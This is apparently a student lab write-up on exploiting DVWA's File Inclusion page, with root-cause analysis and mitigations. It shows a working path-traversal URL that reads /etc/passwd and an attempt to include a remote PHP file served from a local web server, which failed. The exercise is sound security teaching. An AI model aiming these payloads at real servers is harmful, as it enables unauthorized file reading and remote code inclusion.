# File Inclusion — DVWA

## Local File Inclusion (LFI)

DVWA's File Inclusion page takes a `page` parameter and includes it directly:
```
http://127.0.0.1:42001/vulnerabilities/fi/?page=../../../../../../etc/passwd
```
Path traversal (`../../..`) escapes the intended `include.php`/`file1.php` whitelist and reads an arbitrary file on the server — in this case `/etc/passwd`, dumping real system accounts including the lab's own users (`root`, `aniltalluri`, service accounts like `wazuh-indexer`) (S15).

## Remote File Inclusion (RFI) attempt

A local HTTP server was started to host a test payload:
```bash
mkdir -p ~/task3/rfi-host
echo '<?php echo "RFI TEST"; ?>' > ~/task3/rfi-host/evil.txt
cd ~/task3/rfi-host && python3 -m http.server 8888
```
Attempted inclusion:
```
http://127.0.0.1:42001/vulnerabilities/fi/?page=http://127.0.0.1:8888/evil.txt
```
Result: the page renders blank — no code execution. This is because `allow_url_include` is disabled in PHP's configuration on this install, which is itself a secure default (S16).

## Root cause

User input passed directly into a PHP `include()`/`require()` call without validating against a strict allow-list of filenames.

## Mitigation

- Never build include/require paths from user input; use a server-side whitelist mapping short IDs to fixed file paths.
- Keep `allow_url_include=Off` and `allow_url_fopen=Off` where possible (reduces RFI risk even if LFI exists).
- Apply the principle of least privilege to the web server process so even a successful LFI exposes as little as possible.

## Screenshots

S15 (LFI), S16 (RFI blocked)
